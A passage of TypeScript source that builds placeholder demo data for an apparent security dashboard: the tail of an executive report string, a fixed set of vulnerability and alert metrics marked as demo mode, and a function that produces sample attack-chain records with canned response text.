    `Immediate board-level attention is required for the critical findings outlined in this report.\n\n` +
    `BUSINESS IMPACT: Estimated total financial exposure from identified vulnerabilities exceeds $12.4M. ` +
    `Regulatory non-compliance creates additional liability under GDPR ($2.1M max fine) and PCI-DSS ($100K/month penalties).\n\n` +
    `RECOMMENDED ACTIONS: (1) Emergency patching for critical vulnerabilities within 24 hours. ` +
    `(2) Incident response retainer activation. (3) Board security briefing within 72 hours. ` +
    `(4) External penetration test to validate remediation effectiveness.`
  );
}

// ─── Demo Metrics (Stable, no Math.random()) ──────────────────────────────────

export function getDemoMetrics() {
  return {
    isDemoMode: true,
    securityScore: 62,
    riskExposure: 38,
    threatLevel: "HIGH",

    // Red Ops
    completedScans: 25,
    activeScans: 12,
    totalVulnerabilities: 70,
    criticalVulnerabilities: 14,
    highVulnerabilities: 23,
    mediumVulnerabilities: 21,
    lowVulnerabilities: 12,
    attackChainsDiscovered: 15,
    lootItemsHarvested: 15,
    shadowLogicFindings: 40,

    // Blue Guard
    securityAlerts: 40,
    openAlerts: 18,
    remediationTickets: 25,
    appliedPatches: 18,
    pendingPatches: 7,
    activeInvestigations: 10,
    mtdRotations: 8,
    ashRestores: 8,
    interdictionsBlocked: 8,

    // Command Center
    executiveReports: 8,
    complianceScore: 68,
    estimatedFinancialExposure: 24700000,
    assetsMonitored: 37,
    agentsDeployed: 31,

    // Story: Discovery → Exploitation → Detection → Investigation → Remediation → Reporting
    storyStage: "remediation",
    storyProgress: 85,
  };
}

// ─── Attack Chain Data (static, for API) ─────────────────────────────────────

export function getDemoAttackChains() {
  return ATTACK_CHAIN_TEMPLATES.map((chain, i) => ({
    id: `demo-chain-${String(i + 1).padStart(3, "0")}`,
    scanId: DEMO_SCAN_IDS.completed[i % 25],
    name: chain.name,
    stage: chain.stage,
    mitreIds: chain.mitreIds,
    confidence: chain.confidence,
    exploitability: chain.exploitability,
    vulnerabilities: 2 + (i % 5),
    status: i < 8 ? "active_threat" : "contained",
    discoveredAt: new Date(Date.now() - (80 - i * 5) * 86400000).toISOString(),
    blueGuardResponse:
      i < 8
        ? `SOC incident SOC-2024-${1000 + i} opened. MTD evasion deployed. Attack chain under active monitoring.`
        : `Chain neutralized. All ${2 + (i % 5)} vulnerabilities patched. Retrospective complete.`,
  }));
}
